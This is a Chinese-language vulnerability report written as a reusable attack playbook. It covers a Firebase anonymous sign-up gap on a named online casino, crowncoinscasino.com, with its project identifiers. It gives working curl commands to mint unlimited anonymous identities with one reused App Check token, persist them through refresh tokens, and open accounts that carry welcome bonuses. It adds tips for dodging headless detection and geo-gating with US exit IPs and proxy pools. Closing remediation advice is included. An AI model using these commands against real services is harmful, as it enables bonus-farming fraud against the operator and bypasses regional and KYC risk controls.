# Firebase 匿名认证仅受 App Check 保护：accounts:signUp 可无限铸造生产可接受的身份（多账号/欢迎奖金农场）

## 一、漏洞模式（打同类目标照此判定）
站点使用 Firebase Identity Project 作为身份提供方（示例实测：projectNumber 127259169819，web appId `1:127259169819:web:fce5ec43267cc3bb1f54be`），且同时满足：
- 匿名认证（anonymous provider）开启，匿名 `accounts:signUp` **不要求 reCAPTCHA token**，只要求 `X-Firebase-AppCheck` 头；
- App Check（reCAPTCHA Enterprise）token 由站点页面 SDK 正常浏览时自动铸造，ttl=43200s（12h），**可跨请求、跨身份复用**；
- 匿名用户返回的 refreshToken 长期有效，可无限续铸 idToken（exp 3600s，aud=项目名）；
- 对照：邮箱注册/密码重置/密码登录均被 reCAPTCHA + Email Enumeration Protection 正确保护 —— 说明 reCAPTCHA 只覆盖邮件路径，匿名路径是配置缺口。
若后端生产 API 直接接受这类 idToken 并开通正式业务账号（含注册奖励），即构成可脚本化多账号/奖励农场入口。

## 二、前置条件
1. 一枚 App Check token：用**真实（非 headless）浏览器**打开目标站点，页面 Firebase SDK 自动调 `exchangeRecaptchaEnterpriseToken` 兑换，从 CDP/DevTools Network 抓响应即可；12h 有效、可复用。headless 浏览器会被 "App attestation failed" 拒绝。
2. 目标的 Firebase Web API key（前端配置里公开，无需破解）。
3. 无需任何账号、无需 reCAPTCHA token、无需付费。
4. 要打通生产 API 消费（开号领奖）还需满足后端地域门禁的出口 IP（本例需 US 出口）。

## 三、复现命令（bash）
```bash
K='<Firebase Web API key>'        # 前端公开，从站点 bundle/页面配置取
AC='<appCheckToken>'              # 12h 有效，可复用

# 0)（可选，说明 App Check token 来源）在真实浏览器内由站点 SDK 发起：
# POST https://content-firebaseappcheck.googleapis.com/v1/projects/<PROJECT>/apps/<APP_ID>:exchangeRecaptchaEnterpriseToken?key=$K
# body {"recaptcha_enterprise_token":"<页面 grecaptcha 产出的 token>"}
# -> 200 {"token":"eyJraWQi...","ttl":"43200s"}

# 1) 匿名注册（不需要 reCAPTCHA token）-> 拿 idToken/refreshToken/localId
curl -s -X POST "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$K" \
  -H "Content-Type: application/json" -H "X-Firebase-AppCheck: $AC" \
  -d '{"returnSecureToken":true}'
# -> 200 {"idToken":"eyJhbGciOi...","refreshToken":"AMf-vBzz...","expiresIn":"3600","localId":"<UID1>"}

# 2) 用同一枚 App Check token 再来一次 -> 另一个全新身份（= 无数量限制，核心判据）
# -> 200 {"localId":"<UID2>",...}

# 3) refreshToken 无限续铸 idToken（身份持久化）
curl -s -X POST "https://securetoken.googleapis.com/v1/token?key=$K" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode "grant_type=refresh_token" --data-urlencode "refresh_token=<refreshToken>"
# -> 200 {"user_id":"<UID>","project_id":"<projectNumber>","expires_in":"3600"}

# 4) 生产 API 消费闭环（本例该站，需 US 出口 IP）
curl -s -X POST "https://api.crowncoinscasino.com/v1/user/login" \
  -H "Authorization: Bearer <idToken>" -H "Content-Type: application/json" -d '{}'
# -> 200 {"user":{"id":9332859,...},"country":"US"}
curl -s "https://api.crowncoinscasino.com/v2/user/get-wallet" -H "Authorization: Bearer <idToken>"
# -> 200 {"gc":100000,"sc":2}   # 每个新匿名身份都开通一个带欢迎奖金的独立平台账号
```

## 四、判据
- **成立**：同一 App Check token 连续两次 `accounts:signUp` 返回两个不同 localId；refresh_token 换新 idToken 200；生产 API Bearer 该 idToken 返回业务账号数据（开号+奖励）。
- **对照实验**（同样带 App Check，应全部被拦，证明缺口只在匿名路径）：

| 接口 | 预期结果 |
|---|---|
| `accounts:signUp`（email+password+clientType=CLIENT_TYPE_WEB） | 400 `MISSING_RECAPTCHA_TOKEN : reCAPTCHA token is missing` |
| `accounts:sendOobCode`（PASSWORD_RESET） | 400 `MISSING_RECAPTCHA_TOKEN`（存在/不存在邮箱回显一致） |
| `accounts:signInWithPassword` | 400 `INVALID_LOGIN_CREDENTIALS`（存在/不存在邮箱一致） |
| `accounts:createAuthUri` | 200 且无 `registered`/`signinMethods` 字段（枚举保护生效） |

## 五、失败时的常见原因
- signUp 返回 401/403 "App attestation failed"：App Check token 无效，或取自动 headless 环境 —— 换真实（headful）浏览器重新抓。
- signUp 返回 `MISSING_RECAPTCHA_TOKEN`：目标已给匿名路径也配了 reCAPTCHA，本漏洞不适用（这是有价值的 negative 结果，应记录）。
- 生产 API 返回地域门禁错误（本例 errorCode 30471）：出口 IP 不在允许地域，换出口再试。
- 开号后出金面被 `ForceKYCError(3084)` 拦：符合预期 —— 本漏洞影响止步于"身份与业务账号层"，KYC 是剩余防线。

## 六、影响与边界
- 影响：多账号/欢迎奖金农场（每枚匿名身份 → 独立平台账号 + 注册奖励，单 token 生命周期内可批量生产）；注册环节验证码成本被完全绕开；refreshToken 使身份长期持久；给地域门禁与 KYC 风控带来批量绕过面（配合代理池可规模化）。
- 边界（实测证据，避免夸大）：GCP 侧无 IAM 权限；Firestore / Realtime Database / Firebase Storage / Hosting 均未开通（分别 404 / "bucket has not been set up properly" / Site Not Found）；项目的两个 API key 均做了服务级限制（maps/gemini/translate/youtube → `API_KEY_SERVICE_BLOCKED`），不存在配额或账单滥用。影响限于身份与业务账号层，定 **medium**。

## 七、修复建议
1. 在 Identity Platform 中关闭匿名认证；确需游客态则改用服务端签发的短期访客令牌，禁止 anonymous provider 直接建立可映射到正式账号的身份。
2. 匿名 `accounts:signUp` 也强制 reCAPTCHA/App Check 联合校验，并对同一 App Check token / IP / 设备指纹做频率与总量限制（当前同一 token 可无限复用创建身份）。
3. 服务端在开通正式账号（领取欢迎奖金）前要求邮箱/手机验证或设备指纹去重，把 KYC/风控前置到账号创建环节，避免匿名身份直接换取有价余额。
4. 监控异常注册模式：同 IP/同 App Check token 下短时间大量新 userId、以及新账号立即领取奖金的行为。
5. 定期审计 Identity Platform 的 sign-in provider 配置与 App Check 配额策略。